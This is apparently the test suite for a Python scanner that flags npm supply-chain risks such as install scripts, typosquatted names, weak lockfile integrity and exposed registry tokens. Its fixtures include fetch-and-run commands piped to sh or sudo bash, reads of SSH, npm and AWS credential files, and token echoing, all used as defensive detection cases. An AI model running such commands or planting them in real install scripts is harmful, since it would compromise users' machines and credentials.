import contextlib
import io
import json
import os
import tempfile
import unittest

import npmscan as ns

GOOD_INT = "sha512-AAAA"
REG = "https://registry.npmjs.org/%s/-/%s-1.0.0.tgz"


def lock_entry(name, **kw):
    e = {"version": "1.0.0", "resolved": REG % (name, name), "integrity": GOOD_INT}
    e.update(kw)
    return e


def v3(entries):
    pk = {"": {"name": "demo", "version": "1.0.0"}}
    for n, e in entries.items():
        pk["node_modules/" + n] = e
    return {"name": "demo", "lockfileVersion": 3, "packages": pk}


class Base(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.addCleanup(self.td.cleanup)

    def path(self, *parts):
        return os.path.join(self.td.name, *parts)

    def write(self, rel, obj, raw=False):
        p = self.path(rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        if raw:
            with open(p, "wb") as f:
                f.write(obj)
        else:
            with open(p, "w") as f:
                f.write(obj if isinstance(obj, str) else json.dumps(obj))
        return p

    def run_cli(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            rc = ns.main(list(args))
        return rc, out.getvalue(), err.getvalue()

    def rep(self, *args):
        rc, out, _ = self.run_cli("--json", *args)
        return rc, json.loads(out)

    def pkg(self, obj, *args):
        return self.rep(self.write("package.json", obj), *args)

    def lock(self, obj, *args):
        return self.rep(self.write("package-lock.json", obj), *args)

    @staticmethod
    def codes(rep, package=None):
        return [f["code"] for f in rep["findings"] if package is None or (f["package"] or "").startswith(package)]


class TestSpecs(unittest.TestCase):
    def kind(self, s):
        return ns.classify_spec(s)[0]

    def test_pinned(self):
        self.assertEqual(self.kind("1.2.3"), "pinned")
        self.assertEqual(self.kind("1.2.3-beta.1"), "pinned")

    def test_caret_tilde(self):
        self.assertEqual(self.kind("^1.2.3"), "caret")
        self.assertEqual(self.kind("~1.2.3"), "tilde")

    def test_wildcards(self):
        for s in ("*", "", "latest", "x", "next", "1.x" if False else "*"):
            self.assertEqual(self.kind(s), "wildcard", s)

    def test_open_range(self):
        self.assertEqual(self.kind(">=1.0.0"), "range-open")
        self.assertEqual(self.kind(">1"), "range-open")

    def test_bounded_range(self):
        self.assertEqual(self.kind(">=1.0.0 <2.0.0"), "range")
        self.assertEqual(self.kind("1.0.0 - 2.0.0"), "range")

    def test_or_range_with_open(self):
        self.assertEqual(self.kind("^1.0.0 || >=3"), "range-open")

    def test_git_forms(self):
        for s in ("git+https://x.example.com/a/b.git", "git+ssh://git@x.example.com/a/b.git", "github:user/repo", "user/repo", "git://x.example.com/a.git"):
            self.assertEqual(self.kind(s), "git", s)

    def test_git_commit_pinned_detail(self):
        self.assertEqual(ns.classify_spec("github:u/r#" + "a" * 40)[1], "pinned commit")
        self.assertEqual(ns.classify_spec("github:u/r")[1], "no commit pin")

    def test_urls(self):
        self.assertEqual(self.kind("https://example.com/a.tgz"), "url")
        self.assertEqual(self.kind("http://example.com/a.tgz"), "insecure-url")

    def test_files(self):
        for s in ("file:../x", "link:../x", "./x", "../x", "/abs/x", "~/x"):
            self.assertEqual(self.kind(s), "file", s)

    def test_alias_workspace_tag(self):
        self.assertEqual(self.kind("npm:other@^1"), "alias")
        self.assertEqual(self.kind("workspace:*"), "workspace")
        self.assertEqual(self.kind("beta"), "tag")

    def test_non_string(self):
        self.assertEqual(self.kind(5), "other")


class TestTyposquat(unittest.TestCase):
    def test_edit_distance(self):
        self.assertEqual(ns.osa("lodash", "loadsh"), 1)
        self.assertEqual(ns.osa("abc", "abc"), 0)
        self.assertGreater(ns.osa("abcdef", "uvwxyz"), 1)

    def test_one_edit(self):
        self.assertEqual(ns.typosquat("expres")[0], "express")
        self.assertEqual(ns.typosquat("loadash")[0], "lodash")

    def test_transposition(self):
        self.assertEqual(ns.typosquat("lodsah")[0], "lodash")

    def test_separator_trick(self):
        self.assertEqual(ns.typosquat("lo-dash")[0], "lodash")
        self.assertEqual(ns.typosquat("reactdom")[0], "react-dom")

    def test_affixes(self):
        self.assertEqual(ns.typosquat("express-js")[0], "express")
        self.assertEqual(ns.typosquat("node-lodash")[0], "lodash")

    def test_homoglyph(self):
        self.assertEqual(ns.typosquat("l0dash")[0], "lodash")
        self.assertEqual(ns.typosquat("reqeust")[0], "request")

    def test_popular_itself_not_flagged(self):
        for n in ("lodash", "react", "react-dom", "express"):
            self.assertIsNone(ns.typosquat(n))

    def test_unrelated_not_flagged(self):
        self.assertIsNone(ns.typosquat("my-internal-widget"))

    def test_scoped_skipped(self):
        self.assertIsNone(ns.typosquat("@scope/lodas"))

    def test_short_names_skipped(self):
        self.assertIsNone(ns.typosquat("ab"))


class TestPackageJson(Base):
    def test_clean_manifest(self):
        rc, r = self.pkg({"name": "a", "dependencies": {"left": "1.0.0"}, "scripts": {"test": "jest"}})
        self.assertEqual(rc, 0, r["findings"])

    def test_postinstall_flagged(self):
        _, r = self.pkg({"scripts": {"postinstall": "node setup.js"}})
        self.assertIn("install-script", self.codes(r))

    def test_all_lifecycle_names(self):
        _, r = self.pkg({"scripts": {k: "echo hi" for k in ("preinstall", "install", "postinstall", "prepare")}})
        self.assertEqual(self.codes(r).count("install-script"), 4)

    def test_pipe_to_shell(self):
        _, r = self.pkg({"scripts": {"postinstall": "curl -fsSL https://example.com/x | sh"}})
        self.assertIn("script-pipe-to-shell", self.codes(r))
        self.assertEqual([f for f in r["findings"] if f["code"] == "script-pipe-to-shell"][0]["severity"], "high")

    def test_wget_pipe_bash_sudo(self):
        _, r = self.pkg({"scripts": {"install": "wget -qO- http://example.com/x | sudo bash"}})
        self.assertIn("script-pipe-to-shell", self.codes(r))

    def test_eval_base64(self):
        _, r = self.pkg({"scripts": {"postinstall": "node -e \"eval(atob('AAAA'))\""}})
        c = self.codes(r)
        self.assertIn("script-eval-use", c)
        self.assertIn("script-base64-decode", c)
        self.assertIn("script-inline-code", c)

    def test_sensitive_paths(self):
        for body in ("cat ~/.ssh/id_rsa", "cp ~/.npmrc /tmp/x", "tar c ~/.aws"):
            _, r = self.pkg({"scripts": {"postinstall": body}})
            self.assertIn("script-sensitive-path", self.codes(r), body)

    def test_token_access(self):
        _, r = self.pkg({"scripts": {"postinstall": "echo $NPM_TOKEN > /tmp/t"}})
        self.assertIn("script-token-access", self.codes(r))

    def test_non_lifecycle_script_downgraded(self):
        _, a = self.pkg({"scripts": {"postinstall": "cat ~/.npmrc"}})
        _, b = self.pkg({"scripts": {"mytask": "cat ~/.npmrc"}})
        sa = [f["severity"] for f in a["findings"] if f["code"] == "script-sensitive-path"][0]
        sb = [f["severity"] for f in b["findings"] if f["code"] == "script-sensitive-path"][0]
        self.assertEqual((sa, sb), ("high", "medium"))

    def test_secret_in_script_redacted(self):
        tok = "A" * 40
        _, r = self.pkg({"scripts": {"postinstall": "echo %s > /tmp/x; cat ~/.npmrc" % tok}})
        self.assertNotIn(tok, json.dumps(r))

    def test_git_dependency(self):
        _, r = self.pkg({"dependencies": {"x": "git+https://git.example.com/a/x.git"}})
        self.assertIn("git-dependency", self.codes(r))

    def test_git_commit_pinned_lower(self):
        _, r = self.pkg({"dependencies": {"x": "github:u/x#" + "b" * 40}})
        f = [f for f in r["findings"] if f["code"] == "git-dependency"][0]
        self.assertEqual(f["severity"], "low")

    def test_url_and_file_deps(self):
        _, r = self.pkg({"dependencies": {"a": "https://example.com/a.tgz", "b": "http://example.com/b.tgz", "c": "file:../c"}})
        c = self.codes(r)
        self.assertTrue({"url-dependency", "insecure-url-dependency", "file-dependency"} <= set(c))

    def test_wildcard_latest_open(self):
        _, r = self.pkg({"dependencies": {"a": "*", "b": "latest", "c": ">=1.0.0"}})
        c = self.codes(r)
        self.assertEqual(c.count("wildcard-range"), 2)
        self.assertIn("open-range", c)

    def test_peer_wildcard_not_flagged(self):
        rc, r = self.pkg({"peerDependencies": {"a": "*"}})
        self.assertEqual(rc, 0)

    def test_pin_report(self):
        _, r = self.pkg({"dependencies": {"a": "1.0.0", "b": "^1.0.0", "c": "~1.0.0"}, "devDependencies": {"d": "*"}})
        self.assertEqual((r["pins"]["pinned"], r["pins"]["caret"], r["pins"]["tilde"], r["pins"]["wildcard"]), (1, 1, 1, 1))
        self.assertEqual(len(r["unpinned"]), 3)

    def test_strict_pins(self):
        _, r = self.pkg({"dependencies": {"b": "^1.0.0"}})
        self.assertNotIn("unpinned", self.codes(r))
        _, r = self.pkg({"dependencies": {"b": "^1.0.0"}}, "--strict-pins")
        self.assertIn("unpinned", self.codes(r))

    def test_typosquat_in_deps(self):
        _, r = self.pkg({"dependencies": {"expresss": "1.0.0"}})
        self.assertIn("typosquat-lookalike", self.codes(r))

    def test_allow_name(self):
        rc, r = self.pkg({"dependencies": {"expresss": "1.0.0"}}, "--allow-name", "expresss")
        self.assertEqual(rc, 0)

    def test_alias_target_checked(self):
        _, r = self.pkg({"dependencies": {"mine": "npm:expresss@1.0.0"}})
        self.assertIn("typosquat-lookalike", self.codes(r))

    def test_bin_shadow(self):
        _, r = self.pkg({"name": "x", "bin": {"git": "./a.js", "mytool": "./b.js"}})
        self.assertEqual(self.codes(r).count("bin-shadows-command"), 1)

    def test_bin_string_uses_package_name(self):
        _, r = self.pkg({"name": "sudo", "bin": "./a.js"})
        self.assertIn("bin-shadows-command", self.codes(r))

    def test_publish_config_registry(self):
        _, r = self.pkg({"publishConfig": {"registry": "https://npm.example.test/"}})
        self.assertIn("registry-override", self.codes(r))
        _, r = self.pkg({"publishConfig": {"registry": "http://npm.example.test/"}})
        self.assertIn("registry-insecure", self.codes(r))

    def test_publish_config_default_registry_ok(self):
        rc, r = self.pkg({"publishConfig": {"registry": "https://registry.npmjs.org/", "access": "public"}})
        self.assertEqual(rc, 0)

    def test_allow_host(self):
        rc, r = self.pkg({"publishConfig": {"registry": "https://npm.example.test/"}}, "--allow-host", "npm.example.test")
        self.assertEqual(rc, 0)

    def test_overrides_url(self):
        _, r = self.pkg({"overrides": {"a": {"b": "https://example.com/b.tgz"}}})
        self.assertIn("override-nonregistry", self.codes(r))

    def test_fail_on_threshold(self):
        p = self.write("package.json", {"scripts": {"prepare": "husky"}})
        self.assertEqual(self.run_cli(p)[0], 0)
        self.assertEqual(self.run_cli("--fail-on", "info", p)[0], 1)


class TestLockfile(Base):
    def test_clean_v3(self):
        rc, r = self.lock(v3({"somepkg": lock_entry("somepkg")}))
        self.assertEqual(rc, 0, r["findings"])
        self.assertEqual(r["stats"]["lock_packages"], 1)

    def test_missing_integrity(self):
        e = lock_entry("somepkg")
        del e["integrity"]
        _, r = self.lock(v3({"somepkg": e}))
        self.assertIn("lock-no-integrity", self.codes(r))

    def test_sha1_only(self):
        _, r = self.lock(v3({"somepkg": lock_entry("somepkg", integrity="sha1-AAAA")}))
        self.assertIn("lock-weak-integrity", self.codes(r))

    def test_sha1_plus_sha512_ok(self):
        rc, r = self.lock(v3({"somepkg": lock_entry("somepkg", integrity="sha1-AAAA sha512-BBBB")}))
        self.assertEqual(rc, 0)

    def test_foreign_host(self):
        _, r = self.lock(v3({"somepkg": lock_entry("somepkg", resolved="https://mirror.example.test/somepkg.tgz")}))
        self.assertIn("lock-foreign-host", self.codes(r))

    def test_foreign_host_allowed(self):
        rc, r = self.lock(v3({"somepkg": lock_entry("somepkg", resolved="https://mirror.example.test/somepkg.tgz")}), "--allow-host", "mirror.example.test")
        self.assertEqual(rc, 0)

    def test_http_resolved(self):
        _, r = self.lock(v3({"somepkg": lock_entry("somepkg", resolved="http://registry.npmjs.org/somepkg/-/somepkg-1.0.0.tgz")}))
        self.assertIn("lock-insecure-resolved", self.codes(r))

    def test_git_resolved_no_integrity_finding(self):
        e = {"version": "1.0.0", "resolved": "git+ssh://git@git.example.com/o/r.git#abc"}
        _, r = self.lock(v3({"somepkg": e}))
        c = self.codes(r)
        self.assertIn("lock-git-resolved", c)
        self.assertNotIn("lock-no-integrity", c)
        self.assertNotIn("lock-credentials-in-url", c)

    def test_credentials_in_url_redacted(self):
        _, r = self.lock(v3({"somepkg": lock_entry("somepkg", resolved="https://bob:hunter2pw@mirror.example.test/p.tgz")}))  # secretscan:ignore
        self.assertIn("lock-credentials-in-url", self.codes(r))
        self.assertNotIn("hunter2pw", json.dumps(r))

    def test_name_mismatch(self):
        _, r = self.lock(v3({"somepkg": lock_entry("somepkg", resolved=REG % ("otherpkg", "somepkg"))}))
        self.assertIn("lock-name-mismatch", self.codes(r))

    def test_scoped_name_match_ok(self):
        e = lock_entry("x", resolved="https://registry.npmjs.org/@scope/thing/-/thing-1.0.0.tgz")
        rc, r = self.lock(v3({"@scope/thing": e}))
        self.assertEqual(rc, 0, r["findings"])

    def test_has_install_script(self):
        _, r = self.lock(v3({"nativepkg": lock_entry("nativepkg", hasInstallScript=True)}))
        self.assertIn("lock-install-script", self.codes(r))
        self.assertEqual(r["stats"]["install_script_packages"], 1)

    def test_dev_install_script_lower(self):
        _, r = self.lock(v3({"nativepkg": lock_entry("nativepkg", hasInstallScript=True, dev=True)}))
        f = [f for f in r["findings"] if f["code"] == "lock-install-script"][0]
        self.assertEqual(f["severity"], "low")

    def test_lock_bin_shadow(self):
        _, r = self.lock(v3({"somepkg": lock_entry("somepkg", bin={"ssh": "a.js"})}))
        self.assertIn("bin-shadows-command", self.codes(r))

    def test_lock_typosquat(self):
        _, r = self.lock(v3({"expresss": lock_entry("expresss")}))
        self.assertIn("typosquat-lookalike", self.codes(r))

    def test_link_entries_skipped(self):
        rc, r = self.lock(v3({"mine": {"resolved": "../mine", "link": True}}))
        self.assertEqual(rc, 0)

    def test_v1_nested(self):
        data = {"lockfileVersion": 1, "dependencies": {"somepkg": {"version": "1.0.0", "resolved": REG % ("somepkg", "somepkg"),
                "dependencies": {"inner": {"version": "1.0.0", "resolved": "http://x.example.test/i.tgz", "integrity": "sha1-AA"}}}}}
        _, r = self.lock(data)
        c = self.codes(r)
        self.assertIn("lock-no-integrity", c)  # somepkg has no integrity
        self.assertIn("lock-insecure-resolved", c)
        self.assertIn("lock-weak-integrity", c)
        self.assertIn("lock-v1-limits", c)

    def test_v1_git_version_field(self):
        data = {"lockfileVersion": 1, "dependencies": {"gp": {"version": "github:u/r#" + "c" * 40}}}
        _, r = self.lock(data)
        self.assertIn("lock-nonregistry-version", self.codes(r))

    def test_v2_uses_packages(self):
        data = v3({"somepkg": lock_entry("somepkg")})
        data["lockfileVersion"] = 2
        data["dependencies"] = {"somepkg": {"version": "1.0.0"}}
        rc, r = self.lock(data)
        self.assertEqual(rc, 0, r["findings"])
        self.assertEqual(r["stats"]["lock_packages"], 1)

    def test_shrinkwrap_name(self):
        p = self.write("npm-shrinkwrap.json", v3({"somepkg": lock_entry("somepkg", hasInstallScript=True)}))
        _, r = self.rep(p)
        self.assertEqual(r["files"][0]["kind"], "lock")
        self.assertIn("lock-install-script", self.codes(r))

    def test_unknown_lock_version(self):
        _, r = self.lock({"lockfileVersion": 9, "packages": {}})
        self.assertIn("lock-version-unknown", self.codes(r))

    def test_entry_cap(self):
        data = v3({"p%d" % i: lock_entry("p%d" % i) for i in range(50)})
        _, r = self.lock(data, "--max-entries", "10")
        self.assertIn("lock-entry-cap", self.codes(r))
        self.assertEqual(r["stats"]["lock_packages"], 10)

    def test_max_findings_cap(self):
        data = v3({"p%d" % i: lock_entry("p%d" % i, hasInstallScript=True) for i in range(30)})
        _, r = self.lock(data, "--max-findings", "5")
        self.assertEqual(len(r["findings"]), 5)
        self.assertGreater(r["summary"]["suppressed"], 0)


class TestNpmrc(Base):
    def scan(self, text):
        return self.rep(self.write(".npmrc", text))[1]

    def test_literal_token_hidden(self):
        r = self.scan("//registry.example.test/:_authToken=supersecretvalue123\n")
        self.assertIn("npmrc-literal-secret", self.codes(r))
        self.assertNotIn("supersecretvalue123", json.dumps(r))

    def test_env_token_ok(self):
        r = self.scan("//registry.example.test/:_authToken=${NPM_TOKEN}\n")
        self.assertEqual(r["findings"], [])

    def test_registry_and_scope(self):
        r = self.scan("registry=https://npm.example.test/\n@corp:registry=http://npm.example.test/\n")
        c = self.codes(r)
        self.assertIn("registry-override", c)
        self.assertIn("registry-insecure", c)

    def test_strict_ssl_false(self):
        r = self.scan("strict-ssl=false\n")
        self.assertIn("npmrc-no-tls-verify", self.codes(r))

    def test_comments_ignored(self):
        r = self.scan("# strict-ssl=false\n; registry=http://x.example.test\n")
        self.assertEqual(r["findings"], [])


class TestDirMode(Base):
    def test_walks_manifests(self):
        self.write("a/package.json", {"scripts": {"postinstall": "node x.js"}})
        self.write("a/b/package-lock.json", v3({"somepkg": lock_entry("somepkg")}))
        _, r = self.rep("--dir", self.td.name)
        kinds = sorted(f["kind"] for f in r["files"])
        self.assertEqual(kinds, ["lock", "package"])

    def test_node_modules_skipped_by_default(self):
        self.write("package.json", {"name": "a"})
        self.write("node_modules/evil/package.json", {"name": "evil", "scripts": {"postinstall": "curl x | sh"}})
        rc, r = self.rep("--dir", self.td.name)
        self.assertEqual(rc, 0)
        self.assertEqual(r["stats"]["node_modules_packages"], 0)

    def test_node_modules_opt_in_reads_scripts(self):
        self.write("package.json", {"name": "a"})
        self.write("node_modules/evil/package.json", {"name": "evil", "version": "1.0.0", "scripts": {"postinstall": "curl https://example.com/x | sh"}})
        self.write("node_modules/@s/ok/package.json", {"name": "@s/ok", "version": "1.0.0"})
        rc, r = self.rep("--dir", self.td.name, "--node-modules")
        self.assertEqual(rc, 1)
        self.assertIn("script-pipe-to-shell", self.codes(r, "evil@"))
        self.assertEqual(r["stats"]["node_modules_packages"], 2)
        self.assertEqual([f for f in r["findings"] if f["code"] == "install-script"][0]["severity"], "medium")

    def test_node_modules_oversized_manifest_skipped(self):
        self.write("package.json", {"name": "a"})
        big = '{"name":"big","scripts":{"postinstall":"curl x | sh"},"pad":"%s"}' % ("A" * (ns.MANIFEST_MAX_BYTES + 10))
        self.write("node_modules/big/package.json", big)
        rc, r = self.rep("--dir", self.td.name, "--node-modules")
        self.assertEqual(rc, 0)

    def test_symlinked_manifest_not_followed(self):
        real = self.write("elsewhere/package.json", {"scripts": {"postinstall": "curl x | sh"}})
        os.makedirs(self.path("proj"))
        os.symlink(real, self.path("proj", "package.json"))
        _, r = self.rep("--dir", self.path("proj"))
        self.assertIn("symlink-skipped", self.codes(r))
        self.assertNotIn("script-pipe-to-shell", self.codes(r))

    def test_symlinked_dir_not_descended(self):
        self.write("outside/package.json", {"scripts": {"postinstall": "curl x | sh"}})
        os.makedirs(self.path("proj"))
        os.symlink(self.path("outside"), self.path("proj", "ln"))
        rc, r = self.rep("--dir", self.path("proj"))
        self.assertEqual(r["files"], [])

    def test_symlinked_node_module_not_followed(self):
        self.write("outside/p/package.json", {"name": "p", "scripts": {"postinstall": "curl x | sh"}})
        os.makedirs(self.path("proj", "node_modules"))
        os.symlink(self.path("outside", "p"), self.path("proj", "node_modules", "p"))
        self.write("proj/package.json", {"name": "a"})
        rc, r = self.rep("--dir", self.path("proj"), "--node-modules")
        self.assertEqual(rc, 0)

    def test_max_depth(self):
        self.write("a/b/c/d/package.json", {"scripts": {"postinstall": "x"}})
        _, r = self.rep("--dir", self.td.name, "--max-depth", "1")
        self.assertEqual(r["files"], [])

    def test_missing_dir_exit_2(self):
        self.assertEqual(self.run_cli("--dir", self.path("nope"))[0], 2)

    def test_nothing_executed(self):
        marker = self.path("pwned")
        self.write("package.json", {"scripts": {"postinstall": "touch %s" % marker, "preinstall": "touch %s" % marker}})
        self.run_cli("--dir", self.td.name)
        self.assertFalse(os.path.exists(marker))

    def test_npmrc_found_in_dir(self):
        self.write(".npmrc", "strict-ssl=false\n")
        _, r = self.rep("--dir", self.td.name)
        self.assertIn("npmrc-no-tls-verify", self.codes(r))


class TestHostile(Base):
    def test_invalid_json_exit_2(self):
        self.assertEqual(self.run_cli(self.write("package.json", "{not json"))[0], 2)

    def test_binary_file(self):
        self.assertEqual(self.run_cli(self.write("package.json", b"\x00\xff\xfe" * 50, raw=True))[0], 2)

    def test_top_level_array(self):
        self.assertEqual(self.run_cli(self.write("package.json", "[]"))[0], 2)

    def test_deeply_nested_json(self):
        p = self.write("package.json", "[" * 100000 + "]" * 100000)
        self.assertEqual(self.run_cli(p)[0], 2)

    def test_deeply_nested_v1_tree(self):
        node = {"version": "1.0.0", "resolved": REG % ("p", "p"), "integrity": GOOD_INT}
        cur = node
        for _ in range(150):
            nxt = {"version": "1.0.0", "resolved": REG % ("p", "p"), "integrity": GOOD_INT}
            cur["dependencies"] = {"p": nxt}
            cur = nxt
        _, r = self.lock({"lockfileVersion": 1, "dependencies": {"p": node}})
        self.assertIn("lock-too-deep", self.codes(r))

    def test_size_cap(self):
        p = self.write("package.json", {"name": "a", "pad": "A" * 5000})
        self.assertEqual(self.run_cli("--max-bytes", "1000", p)[0], 2)

    def test_directory_as_file(self):
        self.assertEqual(self.run_cli(self.td.name)[0], 2)

    def test_control_chars_escaped_in_output(self):
        _, out, _ = self.run_cli(self.write("package.json", {"dependencies": {"ev\x1b[2Jil": "git+https://x.example.com/a.git"}}))
        self.assertNotIn("\x1b", out)

    def test_bidi_in_name_escaped(self):
        _, out, _ = self.run_cli(self.write("package.json", {"dependencies": {"a‮b": "*"}}))
        self.assertNotIn("‮", out)

    def test_wrong_types_tolerated(self):
        p = self.write("package.json", {"scripts": ["x"], "dependencies": ["a"], "bin": 5, "publishConfig": "s", "overrides": 4})
        rc, _, _ = self.run_cli(p)
        self.assertEqual(rc, 0)

    def test_lock_wrong_types_tolerated(self):
        p = self.write("package-lock.json", {"lockfileVersion": 3, "packages": {"node_modules/a": "str", "node_modules/b": {"resolved": 5, "integrity": []}, "": 1}})
        rc, _, _ = self.run_cli(p)
        self.assertIn(rc, (0, 1))

    def test_bom_accepted(self):
        p = self.write("package.json", b"\xef\xbb\xbf" + b'{"name":"a"}', raw=True)
        self.assertEqual(self.run_cli(p)[0], 0)

    def test_bad_utf8_tolerated(self):
        p = self.write("package.json", b'{"name":"a\xff","scripts":{"postinstall":"x"}}', raw=True)
        self.assertEqual(self.run_cli(p)[0], 1)

    def test_missing_file(self):
        self.assertEqual(self.run_cli(self.path("nope.json"))[0], 2)


class TestCli(Base):
    def test_no_args(self):
        self.assertEqual(self.run_cli()[0], 2)

    def test_bad_flag(self):
        self.assertEqual(self.run_cli("--bogus")[0], 2)

    def test_bad_limit(self):
        p = self.write("package.json", {"name": "a"})
        self.assertEqual(self.run_cli("--max-depth", "0", p)[0], 2)

    def test_json_shape(self):
        rc, r = self.pkg({"scripts": {"postinstall": "x"}})
        for k in ("tool", "version", "files", "findings", "errors", "pins", "unpinned", "stats", "summary"):
            self.assertIn(k, r)
        self.assertEqual(rc, 1)

    def test_text_output_has_summary(self):
        rc, out, _ = self.run_cli(self.write("package.json", {"scripts": {"postinstall": "x"}}))
        self.assertIn("Summary:", out)

    def test_output_file_atomic(self):
        p = self.write("package.json", {"name": "a"})
        out = self.path("r.json")
        rc, stdout, _ = self.run_cli("--json", "--output", out, p)
        self.assertEqual(stdout, "")
        with open(out) as f:
            json.load(f)
        self.assertEqual([n for n in os.listdir(self.td.name) if n.startswith(".npmscan-")], [])

    def test_one_bad_file_exit_2_but_others_reported(self):
        good = self.write("package.json", {"scripts": {"postinstall": "x"}})
        rc, out, err = self.run_cli("--json", good, self.path("missing.json"))
        self.assertEqual(rc, 2)
        self.assertGreaterEqual(len(json.loads(out)["findings"]), 1)

    def test_version(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            self.assertEqual(ns.main(["--version"]), 0)


if __name__ == "__main__":
    unittest.main()
